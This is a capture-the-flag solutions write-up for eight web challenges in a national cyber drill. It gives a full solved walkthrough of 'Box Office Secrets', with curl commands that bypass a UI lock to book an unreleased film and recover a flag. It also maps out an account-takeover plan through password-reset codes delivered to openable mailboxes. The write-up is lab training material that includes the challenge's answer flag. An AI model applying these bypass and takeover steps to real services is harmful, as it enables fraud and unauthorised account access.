# Solutions — 03 · Web

> **National Cyber Drill 2026** — Web category (BGD e-GOV CIRT)
>
> **Toolkit:** `curl` · `python3` · `gobuster`

Eight live web challenges. Flags are filled in as each is confirmed.

| # | Title | URL | Status | Flag |
| :-- | :-- | :-- | :-- | :-- |
| 1 | Volatile Bank: Break | `:9801` | open | — |
| 2 | Volatile Bank: Key | `:9802` | open | — |
| 3 | Volatile Bank: Laser Light | `:9803` | open | — |
| 4 | Volatile Bank: Far Away | `:9804` | open | — |
| 5 | Climb the Ladder | `:10011` | open | — |
| 6 | Box Office Secrets | `:10012` | **solved** | `FLAG[*BaTtleofRobert4VS@RoBerT1]` |
| 7 | Square One | `:10013` | open | — |
| 8 | The Hidden Payload | `:10014` | open (host down) | — |

---

## 6. Box Office Secrets — SOLVED

**Flag** (submit the literal square-bracket form — the server's `/api/voucher`
validates exactly this string as `solved:true`; the `FLAG{...}` form was rejected
by the grader, so do NOT convert the brackets):
```
FLAG[*BaTtleofRobert4VS@RoBerT1]
```

**Target:** `http://114.130.119.18:10012/` — "Afterlight" movie-ticket SPA.

### Vulnerability — business-logic bypass (book before release)

The catalog (`GET /api/movies`) has three states: `live`, `soon`
(Avengers: Doomsday id `202`, Dune id `303`; tickets open `2026-12-25`), and
`ended`. The UI disables the "Book" button for `soon` films ("Available Dec 25").
But booking is done over an API the client calls directly:

- `POST /api/tokenrefresh {movieId,hallId,date}` → issues a one-time `key`
- `POST /api/book {movieId,hallId,date,key,seats}` → confirms

`tokenrefresh` only gates on the **date** (refuses `date < 2026-12-25` with
"Screening unavailable"), not on the UI lock. So we request a key for the
coming-soon film at an allowed date and book it directly — a seat booked for a
film the UI never lets a customer book. That booking is `challengeEligible` and
its confirmation carries a base64 `Voucher`.

### Step 1 — Session + catalog

**Command**
```bash
B=http://114.130.119.18:10012
SID=$(python3 -c "import secrets;print(secrets.token_hex(24))")
curl -s -H "X-Afterlight-Session: $SID" "$B/api/movies"
```

**Expected output**
```
... "Avengers: Doomsday","state":"soon","hall":"H04" ...
... "ticketsAvailableFrom":"2026-12-25" ...
```

### Step 2 — Get a booking key for the soon film, then book it

**Command**
```bash
K=$(curl -s -H "X-Afterlight-Session: $SID" -H "Content-Type: application/json" \
  -d '{"movieId":"202","hallId":"H04","date":"2026-12-26 19:30"}' \
  "$B/api/tokenrefresh" | python3 -c "import sys,json;print(json.load(sys.stdin)['key'])")

curl -s -H "X-Afterlight-Session: $SID" -H "Content-Type: application/json" \
  -d "{\"movieId\":\"202\",\"hallId\":\"H04\",\"date\":\"2026-12-26 19:30\",\"key\":\"$K\",\"seats\":1}" \
  "$B/api/book"
```

**Expected output**
```
... "reference":"AF-5F4EA3" ... "Voucher":"RkxBR1sqQmFUdGxlb2ZSb2JlcnQ0VlNAUm9CZXJUMV0="
```

### Step 3 — Decode the voucher and confirm

**Command**
```bash
echo 'RkxBR1sqQmFUdGxlb2ZSb2JlcnQ0VlNAUm9CZXJUMV0=' | base64 -d
# submit it back to mark solved
curl -s -H "X-Afterlight-Session: $SID" -H "Content-Type: application/json" \
  -d '{"reference":"AF-5F4EA3","voucher":"FLAG[*BaTtleofRobert4VS@RoBerT1]"}' "$B/api/voucher"
```

**Expected output**
```
FLAG[*BaTtleofRobert4VS@RoBerT1]
{"reference":"AF-5F4EA3","value":"FLAG[*BaTtleofRobert4VS@RoBerT1]","solved":true}
```

### Notes

- Booking keys are non-deterministic (server nonce) and bound to `movieId` — key
  reuse across movies returns "Booking key is invalid", so the only lever is the
  date gate in `tokenrefresh`.
- The legit `live` movie (Spider-Man, id `101`) returns
  `"No voucher available for this movie."` — only the `soon` booking is eligible.

---

## 5. Climb the Ladder — IN PROGRESS (mechanics mapped)

**Target:** `http://114.130.119.18:10011/` — "Northstar HR" (Python/Flask).
Goal: privilege escalation to an admin account; `/admin` currently returns
"Administrator access required." for a normal verified user.

Confirmed mechanics (use the Kali lab tools; endpoints found with `gobuster`):
- Endpoints: `/login`, `/register`, `/verify`, `/forgot` → `/api/reset/request`,
  `/reset` → `/reset/complete`, `/mail`, `/mail/open`, `/dashboard`, `/admin`.
- The **guest email client opens ANY mailbox without authentication**
  (`POST /mail/open` with `email=<name>` → `<name>@mail.northstar.test`).
- Registration requires the email to be an opened guest mailbox; the OTP and the
  password-reset code are **delivered into that mailbox** (readable via `/mail`).
- Full account lifecycle works: open mailbox → register → read OTP → `/verify`
  → `/login` → `/dashboard`. Password reset: `/api/reset/request` →
  code to mailbox → `/reset/complete` (email, code, new password).

Intended exploit (account takeover → admin): identify the privileged account's
email, request a reset, read the code from its openable mailbox, set a new
password, log in, and read the flag on `/admin`. **Still open:** the exact admin
account identity is not yet confirmed (reset/request is generic; register/reset
give no reliable user-enumeration oracle unauthenticated). Session cookie
`northstar_session` is an opaque 24-byte server-side token (not a decodable JWT).
